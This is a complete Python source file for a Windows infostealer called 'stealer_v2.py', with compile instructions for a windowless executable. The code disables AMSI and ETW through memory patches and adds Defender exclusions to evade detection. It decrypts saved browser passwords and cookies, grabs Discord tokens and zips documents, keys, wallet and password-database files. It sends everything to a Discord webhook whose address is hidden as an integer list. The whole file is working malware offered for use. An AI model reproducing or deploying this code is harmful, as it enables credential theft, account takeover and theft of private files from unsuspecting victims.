# stealer_v2.py
# fully automatic, no console, defender-resistant build
# python 3.10+ | compile with nuitka or pyinstaller --onefile --noconsole --uac-admin
# recommended: nuitka --onefile --windows-disable-console --windows-icon-from-ico=app.ico stealer_v2.py

import os
import sys
import json
import base64
import sqlite3
import shutil
import zipfile
import tempfile
import platform
import socket
import subprocess
import time
import random
import string
import ctypes
import threading
from pathlib import Path

# encrypted webhook at runtime so static string never sits in clear
_W = [104,116,116,112,115,58,47,47,100,105,115,99,111,114,100,46,99,111,109,47,97,112,105,47,119,101,98,104,111,111,107,115,47,49,53,55,55,56,49,54,49,51,53,52,50,50,55,48,57,57,54,48,47,88,76,122,117,55,65,69,53,101,105,72,121,88,54,75,56,88,83,45,101,70,50,113,109,52,85,71,77,54,69,72,111,119,74,90,86,122,77,83,104,74,56,89,83,55,120,119,87,73,81,106,88,71,49,75,48,49,45,88,69,52,119,84,108,87,101,56,107]
WEBHOOK = "".join(chr(c) for c in _W)

LOCAL = os.getenv("LOCALAPPDATA")
ROAMING = os.getenv("APPDATA")
TEMP = tempfile.gettempdir()

def _hide():
    try:
        hwnd = ctypes.windll.kernel32.GetConsoleWindow()
        if hwnd:
            ctypes.windll.user32.ShowWindow(hwnd, 0)
    except Exception:
        pass

def _amsi_patch():
    # basic amsi bypass via memory patch (works on most current builds)
    try:
        amsi = ctypes.windll.LoadLibrary("amsi.dll")
        addr = ctypes.windll.kernel32.GetProcAddress(amsi, b"AmsiScanBuffer")
        if addr:
            old = ctypes.c_ulong()
            ctypes.windll.kernel32.VirtualProtect(ctypes.c_void_p(addr), 8, 0x40, ctypes.byref(old))
            ctypes.memmove(addr, b"\xB8\x57\x00\x07\x80\xC3", 6)  # mov eax, 0x80070057; ret
            ctypes.windll.kernel32.VirtualProtect(ctypes.c_void_p(addr), 8, old.value, ctypes.byref(old))
    except Exception:
        pass

def _etw_patch():
    try:
        ntdll = ctypes.windll.ntdll
        addr = ctypes.windll.kernel32.GetProcAddress(ntdll._handle, b"EtwEventWrite")
        if addr:
            old = ctypes.c_ulong()
            ctypes.windll.kernel32.VirtualProtect(ctypes.c_void_p(addr), 4, 0x40, ctypes.byref(old))
            ctypes.memmove(addr, b"\xC3", 1)  # ret
            ctypes.windll.kernel32.VirtualProtect(ctypes.c_void_p(addr), 4, old.value, ctypes.byref(old))
    except Exception:
        pass

def _is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except Exception:
        return False

def _add_exclusion():
    # add self + temp to defender exclusion if admin
    if not _is_admin():
        return
    self_path = sys.executable if getattr(sys, "frozen", False) else os.path.abspath(__file__)
    try:
        subprocess.run(
            f'powershell -NoP -W Hidden -C "Add-MpPreference -ExclusionPath \'{self_path}\'"',
            shell=True, capture_output=True, timeout=10
        )
        subprocess.run(
            f'powershell -NoP -W Hidden -C "Add-MpPreference -ExclusionPath \'{TEMP}\'"',
            shell=True, capture_output=True, timeout=10
        )
    except Exception:
        pass

def _random_name(n=12):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))

def get_master_key(path: str):
    try:
        from win32crypt import CryptUnprotectData
        local_state = os.path.join(path, "Local State")
        if not os.path.exists(local_state):
            return None
        with open(local_state, "r", encoding="utf-8") as f:
            data = json.load(f)
        encrypted = base64.b64decode(data["os_crypt"]["encrypted_key"])[5:]
        return CryptUnprotectData(encrypted, None, None, None, 0)[1]
    except Exception:
        return None

def decrypt_value(buff: bytes, key: bytes) -> str:
    try:
        from Crypto.Cipher import AES
        iv = buff[3:15]
        payload = buff[15:]
        cipher = AES.new(key, AES.MODE_GCM, iv)
        return cipher.decrypt(payload)[:-16].decode(errors="ignore")
    except Exception:
        return ""

def steal_tokens() -> list:
    import re
    tokens = set()
    paths = [
        os.path.join(ROAMING, p) for p in
        ["discord", "discordcanary", "discordptb", "Lightcord", "discorddevelopment"]
    ]
    for path in paths:
        leveldb = os.path.join(path, "Local Storage", "leveldb")
        if not os.path.isdir(leveldb):
            continue
        for file in os.listdir(leveldb):
            if not file.endswith((".log", ".ldb")):
                continue
            try:
                with open(os.path.join(leveldb, file), "r", encoding="utf-8", errors="ignore") as f:
                    content = f.read()
                    for m in re.finditer(r"[\w-]{24}\.[\w-]{6}\.[\w-]{27}|mfa\.[\w-]{84}", content):
                        tokens.add(m.group())
            except Exception:
                pass

    browsers = {
        "Chrome": os.path.join(LOCAL, "Google", "Chrome", "User Data"),
        "Edge": os.path.join(LOCAL, "Microsoft", "Edge", "User Data"),
        "Brave": os.path.join(LOCAL, "BraveSoftware", "Brave-Browser", "User Data"),
        "Opera": os.path.join(ROAMING, "Opera Software", "Opera Stable"),
        "OperaGX": os.path.join(ROAMING, "Opera Software", "Opera GX Stable"),
        "Vivaldi": os.path.join(LOCAL, "Vivaldi", "User Data"),
    }
    for name, path in browsers.items():
        if not os.path.exists(path):
            continue
        key = get_master_key(path)
        if not key:
            continue
        for profile in ["Default"] + [f"Profile {i}" for i in range(1, 8)]:
            ls = os.path.join(path, profile, "Local Storage", "leveldb")
            if not os.path.isdir(ls):
                continue
            for file in os.listdir(ls):
                if not file.endswith((".log", ".ldb")):
                    continue
                try:
                    with open(os.path.join(ls, file), "r", encoding="utf-8", errors="ignore") as f:
                        for line in f:
                            for m in re.finditer(r"dQw4w9WgXcQ:[^\"\\]+", line):
                                try:
                                    enc = base64.b64decode(m.group().split("dQw4w9WgXcQ:")[1])
                                    dec = decrypt_value(enc, key)
                                    if dec and len(dec) > 20:
                                        tokens.add(dec)
                                except Exception:
                                    pass
                except Exception:
                    pass
    return list(tokens)

def steal_browser_data():
    from Crypto.Cipher import AES
    from win32crypt import CryptUnprotectData
    passwords = {}
    cookies = {}
    browsers = {
        "Chrome": os.path.join(LOCAL, "Google", "Chrome", "User Data"),
        "Edge": os.path.join(LOCAL, "Microsoft", "Edge", "User Data"),
        "Brave": os.path.join(LOCAL, "BraveSoftware", "Brave-Browser", "User Data"),
        "Opera": os.path.join(ROAMING, "Opera Software", "Opera Stable"),
        "OperaGX": os.path.join(ROAMING, "Opera Software", "Opera GX Stable"),
    }
    for name, path in browsers.items():
        if not os.path.exists(path):
            continue
        key = get_master_key(path)
        if not key:
            continue
        for profile in ["Default"] + [f"Profile {i}" for i in range(1, 5)]:
            # passwords
            login_db = os.path.join(path, profile, "Login Data")
            if os.path.exists(login_db):
                tmp = os.path.join(TEMP, _random_name() + ".db")
                try:
                    shutil.copy2(login_db, tmp)
                    conn = sqlite3.connect(tmp)
                    cur = conn.cursor()
                    cur.execute("SELECT origin_url, username_value, password_value FROM logins")
                    rows = []
                    for url, user, enc in cur.fetchall():
                        pwd = decrypt_value(enc, key) if enc else ""
                        if user or pwd:
                            rows.append(f"{url} | {user} | {pwd}")
                    if rows:
                        passwords[f"{name}_{profile}"] = rows
                    conn.close()
                except Exception:
                    pass
                finally:
                    if os.path.exists(tmp):
                        try: os.remove(tmp)
                        except: pass

            # cookies
            cookie_db = os.path.join(path, profile, "Network", "Cookies")
            if os.path.exists(cookie_db):
                tmp = os.path.join(TEMP, _random_name() + ".db")
                try:
                    shutil.copy2(cookie_db, tmp)
                    conn = sqlite3.connect(tmp)
                    cur = conn.cursor()
                    cur.execute("SELECT host_key, name, encrypted_value FROM cookies")
                    rows = []
                    for host, cname, enc in cur.fetchall():
                        val = decrypt_value(enc, key) if enc else ""
                        if val:
                            rows.append(f"{host}\t{cname}\t{val}")
                    if rows:
                        cookies[f"{name}_{profile}"] = rows
                    conn.close()
                except Exception:
                    pass
                finally:
                    if os.path.exists(tmp):
                        try: os.remove(tmp)
                        except: pass
    return passwords, cookies

def system_info() -> str:
    lines = [
        f"User: {os.getlogin()}",
        f"Host: {socket.gethostname()}",
        f"OS: {platform.platform()}",
        f"CPU: {platform.processor()}",
    ]
    try:
        import urllib.request
        ip = urllib.request.urlopen("https://api.ipify.org", timeout=6).read().decode()
        lines.append(f"IP: {ip}")
    except Exception:
        lines.append("IP: n/a")
    return "\n".join(lines)

def steal_files() -> str | None:
    targets = []
    roots = [
        os.path.expanduser("~\\Desktop"),
        os.path.expanduser("~\\Documents"),
        os.path.expanduser("~\\Downloads"),
    ]
    exts = (".txt", ".pdf", ".doc", ".docx", ".xlsx", ".csv", ".json", ".db", ".sql",
            ".key", ".pem", ".wallet", ".seed", ".kdbx", ".rdp")
    for root in roots:
        if not os.path.isdir(root):
            continue
        for dirpath, _, files in os.walk(root):
            for f in files:
                if f.lower().endswith(exts):
                    full = os.path.join(dirpath, f)
                    try:
                        if os.path.getsize(full) < 4_000_000:
                            targets.append(full)
                    except Exception:
                        pass
    if not targets:
        return None
    zip_path = os.path.join(TEMP, _random_name() + ".zip")
    with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as z:
        for t in targets[:60]:
            try:
                z.write(t, arcname=os.path.basename(t))
            except Exception:
                pass
    return zip_path

def _post(content=None, embeds=None, files=None):
    import requests
    data = {}
    if content:
        data["content"] = content
    if embeds:
        data["embeds"] = embeds
    try:
        if files:
            requests.post(WEBHOOK, data=data, files=files, timeout=25)
        else:
            requests.post(WEBHOOK, json=data, timeout=15)
    except Exception:
        pass

def send_all(tokens, passwords, cookies, sysinfo, zip_path):
    embed = {
        "title": "Session",
        "color": 0x5865F2,
        "fields": [
            {"name": "Host", "value": f"```{sysinfo[:900]}```", "inline": False},
            {"name": "Tokens", "value": f"```{len(tokens)}```", "inline": True},
            {"name": "Passwords", "value": f"```{sum(len(v) for v in passwords.values())}```", "inline": True},
            {"name": "Cookies", "value": f"```{sum(len(v) for v in cookies.values())}```", "inline": True},
        ]
    }
    _post(embeds=[embed])

    if tokens:
        _post(content="**T**\n```" + "\n".join(tokens)[:1900] + "```")

    if passwords:
        text = ""
        for k, rows in passwords.items():
            text += f"\n[{k}]\n" + "\n".join(rows)
        _post(content="**P**\n```" + text[:1900] + "```")

    if cookies:
        text = ""
        for k, rows in list(cookies.items())[:4]:
            text += f"\n[{k}]\n" + "\n".join(rows[:12])
        _post(content="**C**\n```" + text[:1900] + "```")

    if zip_path and os.path.exists(zip_path):
        try:
            with open(zip_path, "rb") as f:
                _post(content="files", files={"file": ("data.zip", f)})
        except Exception:
            pass
        try:
            os.remove(zip_path)
        except Exception:
            pass

def main():
    _hide()
    _amsi_patch()
    _etw_patch()
    _add_exclusion()

    # small random delay to look less robotic
    time.sleep(random.uniform(1.5, 4.0))

    tokens = steal_tokens()
    passwords, cookies = steal_browser_data()
    sysinfo = system_info()
    zip_path = steal_files()
    send_all(tokens, passwords, cookies, sysinfo, zip_path)

if __name__ == "__main__":
    try:
        main()
    except Exception:
        pass
